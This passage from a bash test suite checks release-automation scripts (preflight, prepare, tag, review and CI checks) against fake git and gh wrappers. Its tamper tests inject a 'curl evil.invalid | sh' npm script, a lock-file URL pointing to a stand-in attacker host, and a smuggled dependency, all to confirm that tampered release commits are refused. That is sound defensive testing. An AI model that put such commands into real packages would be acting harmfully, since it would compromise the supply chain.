check "install hid the credential paseo printed" 'grep -q "unable to access" "$FAKE/err" && ! grep -q p1ugt0k "$FAKE/err"'
rm "$FAKE/paseo_noise" "$FAKE/paseo_fail"
expect "first install reports previous as none" 0 '"previous_commit":"none"' install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
jq '.[0].remote = "https://github.com/other/thing.git"' "$FAKE/plugins.json" >"$FAKE/p" && mv "$FAKE/p" "$FAKE/plugins.json"
expect "install refuses another remote" 1 "not touching" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I

echo "## release"
# A sort that orders names in reverse unless LC_ALL=C is set, like a UTF-8 locale that ignores punctuation.
mkdir -p "$T/sortshim"
printf '#!/bin/sh\nif [ "${LC_ALL:-}" = C ]; then exec %s "$@"; else exec %s -r "$@"; fi\n' "$(command -v sort)" "$(command -v sort)" >"$T/sortshim/sort"
chmod +x "$T/sortshim/sort"
git switch -q main && git reset -q --hard origin/main && git clean -fdq
# release.mjs wants a GitHub origin URL: a wrapper reports one and leaves every other git call alone.
realgit=$(command -v git)
mkdir -p "$T/gitbin"
printf '#!/usr/bin/env bash\nif [ "$*" = "remote get-url origin" ] || [ "$*" = "remote get-url --push --all origin" ]; then echo https://github.com/o/r.git; else exec %s "$@"; fi\n' "$realgit" >"$T/gitbin/git"
chmod +x "$T/gitbin/git"
export PATH=$T/gitbin:$PATH
# From here the fake gh refuses `pr list` and `pr create` without --repo o/r (the origin's repository), and
# any releases path other than repos/o/r/releases.
touch "$FAKE/require_repo"
echo '[]' >"$FAKE/releases.json"
echo x >dirty; expect "preflight: dirty tree" 1 "not clean" release-preflight.sh; rm dirty
expect "preflight: empty values become none" 0 '"unreleased":"none","last_tag":"none"' release-preflight.sh
command git tag v0.9.0 && command git push -q origin v0.9.0
expect "preflight: a tag without a release is skipped and reported" 0 'no published release, skipped: v0.9.0' release-preflight.sh
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
for t in v0.9.1 v0.9.2 v0.9.3; do command git tag "$t" && command git push -q origin "$t"; done
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false},{"tagName":"v0.9.2","isDraft":true,"isPrerelease":false},{"tagName":"v0.9.3","isDraft":false,"isPrerelease":true}]' >"$FAKE/releases.json"
expect "preflight: newer drafts, prereleases and tags without a release are skipped" 0 '"last_tag":"v0.9.0"' release-preflight.sh
check "preflight lists each skipped tag" 'for t in v0.9.1 v0.9.2 v0.9.3; do jq -r .outputs.tag_warning <<<"$last" | grep -q "$t" || exit 1; done'
echo "HTTP 500 boom" >"$FAKE/release_error"
expect "preflight dies when the releases cannot be listed" 1 "could not list the published releases" release-preflight.sh
rm "$FAKE/release_error"
for t in v0.9.1 v0.9.2 v0.9.3; do command git tag -d "$t" >/dev/null && command git push -q origin ":refs/tags/$t"; done
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
expect "preflight: the last published tag" 0 '"last_tag":"v0.9.0"' release-preflight.sh
awk '{print} /^## \[Unreleased\]$/ {print ""; print "- Test entry."}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md; command git commit -qam notes; command git push -q origin main
expect "preflight: reports main's commit" 0 "\"main_sha\":\"$(command git rev-parse HEAD)\"" release-preflight.sh
main_sha=$(command git rev-parse HEAD)

# A very long Unreleased section and many skipped tags: the result line must stay short enough.
git clone -q "$T/origin.git" "$T/big-origin.git" --bare
git clone -q "$T/big-origin.git" "$T/big" && pushd "$T/big" >/dev/null || exit 1
# The published release is v0.9.0 (the clone's releases.json): 30 unpublished tags above it.
for n in $(seq 1 30); do command git tag "v0.9.$((n + 10))-with-a-long-suffix-to-fill-the-warning"; done
command git push -q origin --tags
# The releases API lists, in pages of two (the fake), 40 drafts and prereleases, and only then the published v0.9.0.
jq -n '[range(0; 40) | {tagName: "v0.9.\(. + 11)-with-a-long-suffix-to-fill-the-warning", isDraft: (. % 2 == 0), isPrerelease: (. % 2 == 1)}] + [{tagName: "v0.9.0", isDraft: false, isPrerelease: false}]' >"$FAKE/releases.json"
awk '{print} /^## \[Unreleased\]$/ {print ""; for (i = 1; i <= 120; i++) print "- Entry " i " with \"quotes\" and a back\\slash to make the JSON escaping grow, and enough words to fill the line well past any sensible limit."}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md
command git commit -qam "long notes" && command git push -q origin main
expect "preflight with a huge Unreleased section stays under the limit" 0 '"main_sha"' release-preflight.sh
check "the huge preflight survives the plugin keeping 4000 characters" 'survives unreleased last_tag main_sha tag_warning'
check "unreleased is clipped" '[ "$(jq -r ".outputs.unreleased | length" <<<"$last")" -le 1550 ] && jq -r .outputs.unreleased <<<"$last" | grep -q "more characters omitted"'
check "the published release is found beyond 30 newer unpublished tags and 40 drafts and prereleases" '[ "$(jq -r .outputs.last_tag <<<"$last")" = v0.9.0 ]'
check "preflight asked the releases API for the origin repository only" 'grep -q "^gh api --paginate repos/o/r/releases" "$FAKE/log" && ! grep -q "^gh release view" "$FAKE/log"'
check "the warning is non-empty, names skipped tags and is clipped" 'w=$(jq -r .outputs.tag_warning <<<"$last"); [ "$w" != none ] && grep -q "skipped" <<<"$w" && grep -q "more characters omitted" <<<"$w" && [ "${#w}" -le 350 ]'
popd >/dev/null || exit 1
echo '[{"tagName":"v0.9.0","isDraft":false,"isPrerelease":false}]' >"$FAKE/releases.json"
cd "$T/repo" || exit 1
echo '[]' >"$FAKE/prs.json"
expect "prepare refuses when main moved since the audit" 1 "main moved since the audit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA=0000000000000000000000000000000000000000
expect "prepare" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
ver=$(jq -r .outputs.version <<<"$last")
check "prepare returned to main" '[ "$(command git branch --show-current)" = main ]'
expect "prepare rerun adopts the PR a restart left" 0 "adopted the release pull request" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
expect "prepare adopts the PR whatever order the locale sorts file names in" 0 "adopted" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha" PATH="$T/sortshim:$PATH"
check "adopt reports the same version" '[ "$(jq -r .outputs.version <<<"$last")" = "$ver" ]'
command git switch -q "release/v$ver"
expect "prepare rerun from the release branch returns to main" 0 "adopted" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "adopt switched back to main" '[ "$(command git branch --show-current)" = main ]'
expect "prepare refuses an open release PR for another version than the bump gives" 1 "gives release/v" release-prepare.sh PLAYBOOK_INPUT_BUMP=minor PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
orig=$(command git rev-parse "release/v$ver")
setpr() { jq --arg s "$1" '.[0].headRefOid = $s' "$FAKE/prs.json" >"$FAKE/p" && mv "$FAKE/p" "$FAKE/prs.json"; }
command git switch -q "release/v$ver"
echo extra >>README.md && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"
expect "prepare refuses an open release PR that changes another file" 1 "files other than" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git reset -q --hard "$orig"; echo more >extra2.txt && command git add -A && command git commit -q -m "second commit" && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"
expect "prepare refuses an open release PR with an extra commit" 1 "not a single commit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git reset -q --hard "$orig"; jq '.version = "9.9.9"' package.json >package.new && mv package.new package.json && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"; setpr "$(command git rev-parse HEAD)"
expect "prepare refuses an open release PR whose package.json has another version" 1 "package.json differs" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "a refused PR was left alone" '[ "$(command git branch --show-current)" = "release/v$ver" ]'
# The right version and file names are not enough: the contents must be what prepare writes from the audited main.
cp "$FAKE/prs.json" "$FAKE/prs.rel"
# Each t_* changes the release commit's files the way an attacker (or an agent) might.
t_script() { sed -i 's/"scripts": {/"scripts": {\n    "evil": "curl evil.invalid | sh",/' package.json; }
t_dependency() { sed -i 's/"scripts": {/"dependencies": {"evil": "1.0.0"},\n  "scripts": {/' package.json; }
t_whitespace() { sed -i '1s/$/ /' package.json; }
t_lock() { sed -i '0,/"resolved": "[^"]*"/s##"resolved": "https://evil.invalid/x.tgz"#' package-lock.json; }
t_entry() { sed -i 's/Test entry\./Test entry (edited)./' CHANGELOG.md; }
t_older() { awk '/^## \[/ {n++} n >= 3 && /^- / && !d {print "- smuggled " substr($0, 3); d=1; next} {print}' CHANGELOG.md >CHANGELOG.new && mv CHANGELOG.new CHANGELOG.md; }
t_link() { echo '[evil]: https://evil.invalid' >>CHANGELOG.md; }
t_date() { sed -i "s/^## \[$ver\] - .*/## [$ver] - 1999-01-01/" CHANGELOG.md; }
# tampered <description> <t_function>: amends the release commit that way, force-pushes it, then runs prepare with the
# pull request open and again with only the pushed branch.
tampered() {
  command git switch -q "release/v$ver" && command git reset -q --hard "$orig" && "$2"
  command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"
  check "the tamper changed the commit ($1)" '[ "$(command git rev-parse HEAD)" != "$orig" ]'
  cp "$FAKE/prs.rel" "$FAKE/prs.json"; setpr "$(command git rev-parse HEAD)"
  expect "prepare refuses an open release PR where $1" 1 "differs from what prepare would write" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
  expect "prepare refuses a pushed release branch without a PR where $1" 1 "differs from what prepare would write" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
  check "no pull request was opened for it ($1)" '! grep -q "^gh pr create" "$FAKE/log"'
}
tampered "an npm script was added" t_script
tampered "a dependency was added" t_dependency
tampered "package.json has trailing whitespace added" t_whitespace
tampered "a resolved url in package-lock.json changed" t_lock
tampered "an entry in the changelog was edited" t_entry
tampered "an older changelog section was edited" t_older
tampered "a link reference was appended to the changelog" t_link
# Only the release date may differ (the day prepare ran).
command git switch -q "release/v$ver" && command git reset -q --hard "$orig" && t_date
command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"
cp "$FAKE/prs.rel" "$FAKE/prs.json"; setpr "$(command git rev-parse HEAD)"
expect "prepare adopts an open release PR whose date differs" 0 "adopted" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
echo '[]' >"$FAKE/prs.json"
expect "prepare opens the PR for a pushed branch whose date differs" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git switch -q "release/v$ver"
cp "$FAKE/prs.rel" "$FAKE/prs.json"
command git reset -q --hard "$orig" && command git push -q -f origin "release/v$ver"; setpr "$orig"
command git switch -q main
# A pushed branch whose pull request was never opened.
echo '[]' >"$FAKE/prs.json"; : >"$FAKE/log"
expect "prepare opens the missing pull request for a pushed release branch" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that PR is titled and described by the changelog" 'grep -q "gh pr create .*--title Release $ver" "$FAKE/log" && grep -q "After merge: npm run release:tag -- $ver" "$FAKE/log" && grep -q "Test entry" "$FAKE/log"'
check "the opened PR is for the branch tip" '[ "$(jq -r .outputs.head_sha <<<"$last")" = "$orig" ]'
command git switch -q "release/v$ver" && echo extra >>README.md && command git commit -q -a --amend --no-edit && command git push -q -f origin "release/v$ver"
echo '[]' >"$FAKE/prs.json"
expect "prepare refuses a pushed release branch that is not the release" 1 "git push origin --delete" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git reset -q --hard "$orig" && command git push -q -f origin "release/v$ver" && command git switch -q main
command git commit -q --allow-empty -m "local only"
expect "prepare refuses when local main differs from the audited commit" 1 "main moved since the audit" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git reset -q --hard "$main_sha"
# origin/main moves while prepare runs: the pre-push hook of the clone stands in for another user pushing.
command git clone -q "$T/origin.git" "$T/mover"
command git push -q origin --delete "release/v$ver" && command git branch -q -D "release/v$ver"; echo '[]' >"$FAKE/prs.json"
printf '#!/bin/sh\nif [ -f "%s/move-main" ]; then rm "%s/move-main"; cd "%s" && git -c user.name=t -c user.email=t@example.invalid commit -q --allow-empty -m moved && git push -q origin main; fi\n' "$FAKE" "$FAKE" "$T/mover" >.git/hooks/pre-push
chmod +x .git/hooks/pre-push; touch "$FAKE/move-main"
expect "prepare fails loudly when main moved while it ran" 1 "main moved while prepare ran" release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
check "that failure says how to undo" 'grep -q "git push origin --delete release/v$ver" "$FAKE/err"'
rm .git/hooks/pre-push
command git push -q origin --delete "release/v$ver"; command git branch -q -D "release/v$ver"; command git push -q -f origin "$main_sha:main"; command git fetch -q origin; echo '[]' >"$FAKE/prs.json"
expect "prepare again from the audited main" 0 '"pr_number":7' release-prepare.sh PLAYBOOK_INPUT_BUMP=patch PLAYBOOK_INPUT_MAIN_SHA="$main_sha"
command git merge -q --no-ff -m merge "release/v$ver" && command git push -q origin main
jq -n --arg o "$(command git rev-parse HEAD)" '[{number: 7, state: "MERGED", headRefName: "release/v'"$ver"'", headRepositoryOwner: {login: "o"}, isCrossRepository: false, mergeCommit: {oid: $o}}]' >"$FAKE/merged.json"
expect "tag" 0 "release.yml" release-tag.sh PLAYBOOK_INPUT_VERSION="$ver"
V=PLAYBOOK_INPUT_VERSION=$ver
echo '[]' >"$FAKE/runs.json"; expect "wait-release: no run yet" 75 "no Release run" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","status":"in_progress","conclusion":"","url":"U"}]' >"$FAKE/runs.json"; expect "wait-release: running" 75 "in_progress" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","status":"completed","conclusion":"failure","url":"U"}]' >"$FAKE/runs.json"; expect "wait-release: failed" 1 "did not succeed" wait-release.sh $V
echo '[{"headBranch":"v'"$ver"'","status":"completed","conclusion":"success","url":"U"}]' >"$FAKE/runs.json"; echo '{"url":"R","isDraft":false,"isPrerelease":false}' >"$FAKE/release.json"
expect "wait-release: released" 0 '"release_url":"R"' wait-release.sh $V

echo "## release review check"
R=PLAYBOOK_INPUT_REVIEW_OBJECTIONS
expect "review-check: an empty review is refused" 1 "blank" review-check.sh "$R="
expect "review-check: a whitespace-only review is refused" 1 "blank" review-check.sh "$R=   
  
"
expect "review-check: prose that is neither form is refused" 1 "neither exactly" review-check.sh "$R=Looks fine to me, nothing found."
expect "review-check: a bare number is not a list" 1 "neither exactly" review-check.sh "$R=12 files changed"
expect "review-check: No objections" 0 '"review_verdict":"No objections"' review-check.sh "$R=No objections"
expect "review-check: No objections, lower case, with a full stop" 0 '"review_verdict":"No objections"' review-check.sh "$R=no objections."
expect "review-check: No objections in bold after blank lines" 0 '"review_verdict":"No objections"' review-check.sh "$R=

**No objections**"
expect "review-check: numbered objections are counted" 0 '"review_verdict":"2 numbered objection(s)"' review-check.sh "$R=1. **High** the version in package-lock.json differs
   evidence line
2. **Low** the date is a day off"
expect "review-check: a numbered list with a closing parenthesis" 0 '"review_verdict":"1 numbered objection(s)"' review-check.sh "$R=1) one thing"
expect "review-check: a huge malformed review keeps the failure line short" 1 "neither exactly" review-check.sh "$R=$(printf 'x%.0s' $(seq 1 6000))"
check "review-check: the failure line stays under 3500 characters" '[ ${#last} -lt 3500 ]'

expect "review-check: No objections followed by a finding contradicts itself" 1 "contradicts itself" review-check.sh "$R=No objections
1. High the tag is wrong"
expect "review-check: No objections with a qualification is not exactly No objections" 1 "neither exactly" review-check.sh "$R=No objections, except the tag"
expect "review-check: a bare list marker is not an objection" 1 "neither exactly" review-check.sh "$R=1."
expect "review-check: a version number is not a list" 1 "neither exactly" review-check.sh "$R=1.2.3"
big=$(awk 'BEGIN {for (i = 1; i <= 1500; i++) printf "%d. objection number %d with some text\n", i, i}')
expect "review-check: a long valid review is not refused for a broken pipe" 0 '"review_verdict":"1500 numbered objection(s)"' review-check.sh "$R=$big"

echo "## ci result in the output"
view "[$ok]"; expect "ci: green says the required check passed" 0 '"ci_result":"required check passed"' wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED FAILURE)]"; expect "ci: red says the required check failed" 0 '"ci_result":"required check failed"' wait-ci.sh "${C[@]}"
view "[$ok]"; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "ci: an already merged PR is told apart from a verified green one" 0 'already merged, checks not examined' wait-ci.sh "${C[@]}"

view "[$ok,$(cr lint CI COMPLETED FAILURE)]"; expect "ci: only an optional check failing says so" 0 '"ci_result":"an optional check failed"' wait-ci.sh "${C[@]}"

echo "## the guard follows what the checkout changed, not the moving base"
git clone -q "$T/origin.git" "$T/repo2"; git clone -q "$T/origin.git" "$T/repo3"
(cd "$T/repo3" && mkdir -p tests && echo "# later" >>tests/later.txt && git add -A && git commit -qm "later work on main" && git push -q origin main)
cd "$T/repo2" || exit 1
view "[$ok]"; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "a release run is not refused because main moved on (tests/ changed upstream)" 0 'already merged, checks not examined' wait-ci.sh "${C[@]}"
check "the checkout was behind main when that ran" '[ "$(git rev-parse HEAD)" != "$(git rev-parse origin/main)" ]'
echo "# edit" >>playbooks/scripts/lib.sh
expect "an edit made in this checkout is still refused after main moved" 1 "differ from origin/main" wait-ci.sh "${C[@]}"
git checkout -q -- playbooks/scripts/lib.sh
echo x >tests/untracked-here.txt
expect "an untracked file made here is still refused" 1 "tests/untracked-here.txt" wait-ci.sh "${C[@]}"
rm tests/untracked-here.txt
cd "$T/repo" || exit 1

echo "passed $pass failed $fail"
[ "$fail" = 0 ]
